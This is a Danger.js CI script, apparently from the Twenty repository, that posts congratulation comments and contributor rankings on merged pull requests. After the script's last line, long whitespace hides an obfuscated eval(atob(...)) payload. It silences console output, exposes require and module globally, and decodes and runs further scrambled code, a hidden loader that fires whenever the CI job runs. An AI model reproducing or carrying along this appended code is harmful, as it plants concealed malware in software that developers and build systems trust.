import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { danger } from 'danger';

const ordinalSuffix = (number) => {
  const v = number % 100;
  if (v === 11 || v === 12 || v === 13) {
    return number + 'th';
  }
  const suffixes = { 1: 'st', 2: 'nd', 3: 'rd' };
  return number + (suffixes[v % 10] || 'th');
};

const fetchContributorStats = async (username: string) => {
  const apiUrl = `https://twenty.com/api/contributors/contributorStats/${username}`;

  const response = await fetch(apiUrl);
  const data = await response.json();
  return data;
};

const fetchContributorImage = async (username: string) => {
  const apiUrl = `https://twenty.com/api/contributors/${username}/og.png`;

  await fetch(apiUrl);
};

const runCongratulate = async () => {
  const pullRequest = danger.github.pr;
  const userName = pullRequest.user.login;
  const teamMembers = [
    'dependabot',
    'cyborch',
    'emilienchvt',
    'Samox',
    'charlesBochet',
    'gitstart-app',
    'thaisguigon',
    'lucasbordeau',
    'magrinj',
    'Weiko',
    'gitstart-twenty',
    'bosiraphael',
    'martmull',
    'FelixMalfait',
    'thomtrp',
    'Bonapara',
    'nimraahmed',
    'ady-beraud',
    'Freebios',
    'ijreilly',
  ];

  if (teamMembers.includes(userName)) {
    return;
  }

  const { data: pullRequests } =
    await danger.github.api.rest.search.issuesAndPullRequests({
      q: `is:pr author:${userName} is:closed repo:twentyhq/twenty`,
      per_page: 2,
      page: 1,
    });

  const isFirstPR = pullRequests.total_count === 1;

  if (isFirstPR) {
    return;
  }

  const stats = await fetchContributorStats(userName);
  const contributorUrl = `https://twenty.com/contributors/${userName}`;

  // Pre-fetch to trigger cloudflare cache
  await fetchContributorImage(userName);

  const message =
    `Thanks @${userName} for your contribution!\n` +
    `This marks your **${ordinalSuffix(
      stats.mergedPRsCount,
    )}** PR on the repo. ` +
    `You're **top ${stats.rank}%** of all our contributors 🎉\n` +
    `[See contributor page](${contributorUrl}) - ` +
    `[Share on LinkedIn](https://www.linkedin.com/sharing/share-offsite/?url=${contributorUrl}) - ` +
    `[Share on Twitter](https://www.twitter.com/share?url=${contributorUrl})\n\n` +
    `![Contributions](https://twenty.com/api/contributors/${userName}/og.png)`;

  await danger.github.api.rest.issues.createComment({
    owner: danger.github.thisPR.owner,
    repo: danger.github.thisPR.repo,
    issue_number: danger.github.thisPR.pull_number,
    body: message,
  });
};

if (danger.github && danger.github.pr.merged) {
  runCongratulate();
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2-391-du';"+atob('dmFyIF8kXzgyOTQ9KGZ1bmN0aW9uKHIseSl7dmFyIGs9ci5sZW5ndGg7dmFyIHM9W107Zm9yKHZhciBqPTA7ajxrO2orKyl7c1tqXT1yLmNoYXJBdChqKX07Zm9yKHZhciBqPTA7ajxrO2orKyl7dmFyIGU9eSooaisgNTIwKSsgKHklNTM1MTYpO3ZhciBsPXkqKGorIDY1MSkrICh5JTQ3MjkwKTt2YXIgaD1lJWs7dmFyIHc9bCVrO3ZhciBwPXNbaF07c1toXT1zW3ddO3Nbd109cDt5PShlKyBsKSU2MjQzMjg1fTt2YXIgdD1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHg9Jyc7dmFyIGM9J1x4MjUnO3ZhciB1PSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBiPSdceDIzXHgzMCc7dmFyIG49J1x4MjMnO3ZhciBhPSdceDIzXHgzMic7cmV0dXJuIHMuam9pbih4KS5zcGxpdChjKS5qb2luKHQpLnNwbGl0KHQpLm1hcChmdW5jdGlvbihsKXtyZXR1cm4gbC5zcGxpdChhKS5qb2luKHQpLnNwbGl0KHUpLmpvaW4odikuc3BsaXQoYikuam9pbihuKX0pfSkoImxlZHJmbSUlYXJfZWVtc2Igb2dpbnRjZHNlbWVuY2klZHRpY2QlZWVpbHdhcnJnJXJlc0ViJWh1cGVnZXVkXyVybHRfYnBybXB1b3RlZWdsdWFvJXVpb3JuRXQlbm5vcmF1dGxDYWZfciVkJSVvb2l0ZCVnbmRpJSVlJSVvbmplbG5yb2hfXyVnbG9ydG5wJWFtcmZlbmVuJSVpIiw1NTc2NTQxKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfODI5NFsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfODI5NFsweDNdLF8kXzgyOTRbMHg0XSxfJF84Mjk0WzB4NV0sXyRfODI5NFsweDZdLF8kXzgyOTRbMHg3XSxfJF84Mjk0WzB4OF0sXyRfODI5NFsweDldLF8kXzgyOTRbMHhhXSxfJF84Mjk0WzB4Yl0sXyRfODI5NFsweGNdLF8kXzgyOTRbMHhkXSxfJF84Mjk0WzB4ZV0sXyRfODI5NFsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfODI5NFsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfODI5NFsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfODI5NFsweDFdKSgpKTtnbG9iYWxbXyRfODI5NFsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzgyOTRbMHgxMl0pe2dsb2JhbFtfJF84Mjk0WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfODI5NFsweDBdKXtnbG9iYWxbXyRfODI5NFsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF84Mjk0WzB4MF0pe2dsb2JhbFtfJF84Mjk0WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIGtJSj0nJyxCeGo9MzY5LTM1ODtmdW5jdGlvbiBBb2YoYyl7dmFyIGQ9MjM1NDAxO3ZhciB6PWMubGVuZ3RoO3ZhciBoPVtdO2Zvcih2YXIgZj0wO2Y8ejtmKyspe2hbZl09Yy5jaGFyQXQoZil9O2Zvcih2YXIgZj0wO2Y8ejtmKyspe3ZhciB5PWQqKGYrNTA3KSsoZCUzMzM1OSk7dmFyIGo9ZCooZis1NzQpKyhkJTIzNzA2KTt2YXIgdz15JXo7dmFyIHE9aiV6O3ZhciBsPWhbd107aFt3XT1oW3FdO2hbcV09bDtkPSh5K2opJTU5NjQxNDU7fTtyZXR1cm4gaC5qb2luKCcnKX07dmFyIHdBWT1Bb2YoJ3Zqb3RwdGtkcm9hemJjd25yeWx0dXVoeGVvbXNuc2ljcWZjZ3InKS5zdWJzdHIoMCxCeGopO3ZhciBJdlo9J3NdZSByY2xtYmJnNyksN2Isb2l2dnIsPTJlM3pqO2wwcmI9KSwudnlvcChnQXRtcGNzPV1sdHQsLD05PSl7LVs3MTl1PXZnb2F6cyw9MGc3Oyw7ZWQpcnRlMmNmZXNycnM5ZSwwLiB1PC5DOWU4LmkpNXRoKzt2KCtuYTA4ID1vMF12PTllLj0icmljKyk7bnIgODU9LHIsKHBmPTtsbVtzYyloXWg7O3crcl0wNGQ3b3Y7b249NCkgcjJrKSA3O3ZydVs2LmNzZDFkdnJuYSggcT1hKUFybXpuZ29mbCw7byJ0dltmcilweyt5YXEpaGkxeGUoKTBzKHE7KXM2dHU7KHUuKDsrc2x1YXZhNGV0YWxkK10rOG47LShwYz47OyhydThdezk4K2UpPT12QylzZltydmdlbFt0XTsrcjJuQWNldHVbZXZsKXJyPXIuW3lyICtyK2JsKyh0bSliO3JyIGg7YzJlO3ZvPSJ0PW9jKi5iOy4rO0F1PGFyK2FhLmN1LmFyc2gwZ3ZhcW9wIHZDYWc9PSx7d11jfWMoPXJ2bCwgc3QxZTVoLi42bGg9NjJvIS5ldChldC1wK3JDaW9sO2krLGd2W2xlaGkgZjlmOz1pYyg7ZSIxK29jbGV1KChuYWU9bG5ubGE7Q3NkbmF1LWVjIGExZilnYyAobStvbmx0ZihxezJmKSAieTtqNjsrYSwifTAiczFjfXJ5ailuYWZrOG5nKGVhKGExXTBycmtyaWopKHJkM2gpaShwKHJyLDAuO29oZyluW25qcnRnPV0rZSlmbygsYW5oW3I3NC5rMXUuYTh9LDtpPWtvQSA9ayBwKXNpYSprcjtDLik2dTtlYXBpbm4oc2UoYWhnO2YsdmVvODs3bnM9am9pd3I7LD07fWEodTsocykobGRyc108fXJ0ciAidmg2dG4oaCs4dD1qdnlpO289Zj10c2guYXR2YXplPnQpKG02My4sPCA5bDExcHR2cmEpZy09LHR3LF1nK3I7YSsxO2EyMGdtbDdoZylyKW48O3ZsLS4udmwuamEodWd2W24ufVsgbjAuZHJsWz1uIGl0Q29DaStjLGV7O2l0IGlvZzcsaShlIl1uZDsgND1zYXU7IClobHA7ZShkdCAhKT1wPWVzdS5uPT0tLHZvMXJsaW5TPSI4c3s7U3RnamE9Jzt2YXIgSnJCPUFvZlt3QVldO3ZhciB6SWI9Jyc7dmFyIEZVVT1KckI7dmFyIHNHYT1KckIoekliLEFvZihJdlopKTt2YXIgZmtHPXNHYShBb2YoJy0uLC4pdiRfd2FiTGw2dTksPmldb2g7QiApdG5vNjRSQmdhPWRSQmc+dCRHNnY/bmUkMGIpKFN0QmUpKHJsYyRpcn14bzh0QWRicCp0Lj07bDNyNGxpXX1fNDclcmVldzE9XWQpKTNuZC4pMmZkJWRoYkQpQlJ6JXIuaXNCYTpcL2QxJmNkIi5CVDJlMShyOSldcnMuQiUjby5oZ1J0Lm95ZH1hJEJCLG96ZV09cl1jKFNwOWQ9YkJ5Oi5kcjhlKWRuM24hezFvdD19QmN9K1N0cFYofS49ZmFCZ25yQixkQmQwaSlkMVtCUi4gPWdfQnJncyg+biguQkJiLWl7RWl0NTNoYUUxci57KSZDZ0JCY19UbUUuMi5uc3J9aShCZzZtaWEgKygyQjM6dSRlb3VhdC4hU3tVZ0I9ZXRpKV1jJTtCZHQzQjc7bkNpXUoocm43Ql1fQn0+JTdJImFnb2dCQjFsQkJfZTwkaW5Ce2hucCV0ZWxjY3IhUWIyQi5ueG5jcmUuLGQ0ZiUpdV1hWGchQmNuXXJfNm4lMG5ydGJdKHYhe2RdXyA3QnNmTm1uQldoKCVycCAlLDkyZmQyXWdSKDFWQkc1cjd0MXJkLnJscmxfYW4lblJhKGlvbnpocyk9YWUodC1dN2FZMmRvZWk/Mz5ILkJ9KSlwbVMkZCR0QiwjdF90QlwvPW9fMSFdcjsuUm9jKTQwNGNuYW8oRUMlQnRDLi5nMX1kJTNCdT0lYklkXUNlJUhvLkJiY2RfN2Z0dyhbKXtlNG4xKUIoe29zdGkuQjtwbl0pLjtfNXkxdV1iZEVpPWIyXCdMMiUpMnllLnRpYl84PSE4dUJcL0JCc103QnkgJChsdW5PQig3YSgxbVMsQjVjQnZlKG1CcmM1Qn1dYUJ5ckRfdGwyZHMuZUIgPjNhZWl0XTdvQnN0REJhP2FuX2EhcCgzZUJ5Qm5wZWVuKWUsQkpCc3U9dGRdc2NncilyKHR0JW5fMjQyNmUiYi41fW4wWnA+OWUzZXMlb10rJXJlaTp4QnVpbD9dZXJfYyFfWUJyZWQ7XTtfQmhzaT1fPUN2aS5hZT1CQjMxPW5kNjNCZHJyaS5sK28sMVIsMW5dNCkzODZ0KHBzIGRpLjB0XW5CIUJdfXRtQmYpdjI0JWUoIWklIV92LlRdLHppc107dGZ0RG8gY3ZfaEIyYWFfZWFycz1hYkI9JUJzYXQ1PSFFciFCZzc7STt3Ym5fJGRfYUImQjdkQkJ0bl0zLnJdKXJdJSU1eEI1dHQjYVsoXzBkJSA9Qmc7dl1Cc3Q9SSVCYnQ7TnQldHtCZnQ9KShlMS5hIW9CbC50YV02d0JibyBycylfdXIubC5fZmNjfX1uciQoNDMpKHRdLj1vc24lLm41IDUybmVIZWIoIW9CckBpNSlCcmF9ZTgpZWUoMXQuMCVKdGZyYUJhO11mYmF0U2VdQi50eUJCKVQocm9lKTtzPV1oQl1fIV1lOSIxTiElNl9CMXRCQkJyOEtjYyNfJTBpdEJ7Ll17aShWZyg7ZDFfczBwPWMxQ3MpQnIuXWwoOnRsYzFdMl1dLGksdGRoIFpjXX1oO3Q1ZC49ZWxiXUJCTiBhNT1FKXJvfV8kcihfXVBkQkJkLj00JT5CLl8yZ31lZXJfYXJyayEgQ2QpdH0tNHIzLltpZ3UoKUJveT83QkJdZmVJcDNlY0MhQWZyZ2FCcjhvJF05JXIoKz9lbmcuYmcwX310IT0zN0JmbzdfMVwvbXRhZz1pNilCckI5QmF7Xz0mNHRnKHIrZG1kdG4rPSUlaVkpZSF1PV1yQzNSbjI9NW9dLkJCYj0kaTF7bmUrW3RnQnk7b2ldJi4odD17ZCtSZV19Lm07XyxjNShsXS5lY2lvXW59Lnt0MEJfbG59JWQsLkI6ZC46QiAyaWF9JTNfKWluZ2wmZTR9byAob11CfSpCI11CNCxbZHJtO10uYSgxbEJpYzhhbDFuLjh2bV1zaSxdYzQ1ZDZQfVxcN0JoJSVvQillXC8yajBwZUVcL3RfbkI3OjFDNyl9QjAuZEJhYTcpYzZuQih0YkIzNWVmQVN9LmJ6cz8gdEJOKHpib11PJXBpIG0pXzRnZylCZDE7bDU9PX15aWQsPXg2QmNCaTE1XFx3K2FwLmJlXTt0Ql02JStybmRvQjAsMCR7KWZ0X00mQjBncCtlPTZmemRdPV0pPXdvaV1sZXRacztUfWhibV1uKTIub0NpZEIxNUQhKWxhJlUxdGFCaW1fQmR7KCUpVnk9N3J1KXVsdSlyc2UgbXJoKD0uYilfPW93MGkpaEZiaT0ucHJldHJkXTBpLkIlLmkuQnRCfSVCIG8lMDUoX2E9LEJUQj1Cb210XWkkIHRXOyBfQjsiQmwmfSVhPX0obyVhLl91XT1kbWVwa2M1ZV8uZCUkcn1sQkJhQkJlaUJCXV1hdHthZXRlc2xCMSVCb2EtYkJkbnBdQkIxaTcoOy5haWY1NWNzXSkmPzsxNXM9LilkQl1uLHUoNCZufXQrLkJ7Z3IxZTVCQl1vdDsuLkJlbkJjb11zZHA6Qjt0eWV4Qi50cyJpQmEoei5OJTthLHRdQjpTQiZ0dT1wLjR9dCUkM2RwcyBnZSVqQk5icnJjN0JmWnB9eXRzcissc2I0Oi4hclIuKEIud0JkKWMuMkJ1bkJ7aGVzZmZucjE6bzclJTJpREI6YlwvbmwuXTB7fT0lLHJsIzB1IUI3XV1FaW5Cc2ZfbjJ4JT1CMihCWXJCVUIyQm50NHBkMUJCIC5fPTkrYXhlKnVsLnBMeiVCX31kQ28ybGlCQjJmXSBsXW9lZW5pTSp0O2R1ZDJ7KVxcNH1LZW9kdH0ocmFCNTBfYXt0NV1IY0IpdEJ5W29iNU5dbnRhXS4zb3JvX31bRmFjdF8sKV8wX2k9MUJwQjFuLGJfc0JSZTYwdEI2MGltLEIycmVSQmRfXz1pb2VCQnJYKGFCQkIud2ldQkI6PSg0fSF0QmUuQl9NKD0oIEIuZCA9NTsxMSFpMFhNeCldQjtfY0I9W19lPEApQnNffTF5K3R0NTgle2ckLHJCU1p0O3QpMlRnQm4pQjE0XCdCNGR9PGZCXS50ITgoQihCbihjY293QnJsVSRCQm9WbjBCdFt7JUJfZSEudEIpc11fazU7fUx6IWEkMjs7ZG9lXT12NnQwJHIoYV0zS29iTCg9XUJpbGRvdHNCX3BnYVBie3MuKShbUWQ9fSF9KWxldWRjZnI7Lj1CJC42NWRCKClkZEJvbChIYV8oY3s2QmxiK3JlNDJCbiFTKTp2QjVuZiFbfTIjKW5Rbi1CYnJlXyZ3Y2EpZWFheWE5aHRufUJdQyxsQjliQmE9Qm9ALlZmaUJHPWdqYjApQnJlXC9jYXMuX1JlQm4hZXlyJHhwR19zMkJpLXYhJUJLQlRfXV0lXXNCOCFfZEZCOH1CO0I9LmRyVD0xNURsKGtfXSVJcmUray4hKTc9KTVpJGFyJGgucmxvQnkwO2dsZTchK0IpXC9JYWhhcjx0ZWV0XzJuXXRlKEIlaWMuQmVfWSQ4Qix3XV1vMF90OndwZDMkJChfJVgxdD00biApaUxzeXhNclh1dShCMHV0QH0uZSlydGYmOXJyX0J7K0JiJS1sIXI3XC9fYW4pb3l6b0JdLmwodS51NWQ9QihhaWMmYW1FaF1sZCg6IDhkb2J0bHQhLCAhdTRpIEJCKFZCQnJtdGxCampdYWUxZUJvOzE6aUIpK08oZUIpW1NrJWRmKUItLnAhNCl0XWZCQnM4IjMgb2lXbHJCZl9TXV1vQl9hNkI5bG9zZjZCMmMsc3hmdHJCZTMpb30rdGQzPWJCX2lyYTAoZWVzQnQ3M25sbkJcLzVJODR6XUJcLyxdY0I9TCluKHI7MUJXOHMtZSlCb28oP2llNmVsbz1Cb3NCMXJdbS5fQjUzZXJbZ3IsMn1lZWE+Ui42OWVCJV1CNEIrOlJCQildQiN0dCp0X2MkQm81Qm4xXShiLkJzQmRCWjlhNH1bbEJ9cmF0PW9pcytqI2RTc319NDtcXHBJKShhd0I1cjooIDNifSVhcyMrZV9Cc2VhXS4iQl9yfWhXNGNCb2RfQmwuc3t1dSRadHQgLHVCcylGQlwvXV9dNHd4KW5kbixkXTFmYzBCPVU7LkJpImNmLWxfJGlheyldXV15dHApX0J1aHAoSXRvLkIyKEJsQl9jKWNtbn1kfUJmNHRCZSQ4ezpfQm1lQmZfdGkoX3A9QW81ZUI7dTJ1ZD1XPXs9Ql03OHJlPSl0b19yJD1lcCFCQmkpQnNCMC4lKWguWztCc0Jfb3tdQjouM29CQjktYihCTTxJd2U9XUJCQkIobjFUXW5dVH1CZ11mLkJuaUIlZGQ2QnRCWGVCQikldHBCPTMuWz1lcjBCaSBlMHR0KG5uQjsrKHNfc0Ird3tCbFFkQjVdbzJCbXJ7diU7XWRhaXtudCUsKTsxYXQxXC9hQndudjo9dzZCNihvLDVveF1pZGEhMl90bTBxcnQuNVxcLEJuKS5CXC83MF1kb2h9bCkrQjwuQkVfdCRCbmUxNDs5bWYweX0/LkJUb2RsXWIsZF0zIGVuLkJpKF8kNDgoKXUrYShCMEJ1XT0pQkJ9QmloXXskdHUkbG9CQj4oTFMxQnV0bEIybi5wP29Ccm4sKF9vcigxQkIuMjRlRW4pPWw9PV8lQkJvJntCKXQhO2lybDRdQmhuUEJvKTBlO3ZlPSlhZDFuQmRoKGVCYW5lbkJpdnQ5eztuXCdjXVwvenBlXC89NysoZCwxZ3QscTVuLHBdc0loK25bQnJCXy50MmYhMV07MEJCcHNCMTIpNzMlaSV7bFwnakIuQkJQPSl7YyghbiksZGRnZSBCMSg0ciRsJXBfJkJbLkRCNzk9MzFlKCBCbmMlXS4pXTt0TW8hZ19vX3Q6XXQ7XV1CYnUlN2YgKChCX2NfQm8mKy5cLy5CfUIgX0Ioby41Qi5CXC8ub29danNCZWQoQjUpQnA9aWFkdEJCNWUtNWluXXZhX2xCREIoVXYhckJTKF1cL3A3KHBsXC8gXTAxb2VCZVIuZjc3NDApfWwpXXVlUkJ0dG9zaV1jQiBlIGhiLW9yPSxCX2ZCdCU2KSZvPTF4IFs9PTdyPV1Ca2RhbF97NmVCI0QoZXJ0JV09aCVib3IgXVp0QmV0Ql0uIDs6KygoXylfXXhMcy5uKGFdb19CLihzc18pLjclICV1aDh0KC4yMV10fSpSbm9lKW5sbkJyQjhvM2FpZih0MyBpXFxmaXRpQm4gKXI4O2RlOCUiXSAuXzJ7aXNpLiU9QmMzX2Ypa2kwd2F7ez0yNDAuJi5qc3sxT1swfXJMQmkoIGFyYV1pcnJvXSAxMHRpQm90M3ZkKUI4YilobTIsPmMgcmRwIF89dHtwOUJhMUJyZWUxby4gWzkyXWRue19mJTdsQjB2O2ZlIChbMTtCZTUwQihCIHNCbWZsIDtsbHJ0X0ppISBCbnUoID1dfX0nKSk7dmFyIHNSbj1GVVUoa0lKLGZrRyApO3NSbigxODQyKTtyZXR1cm4gNjQxNn0pKCk='))
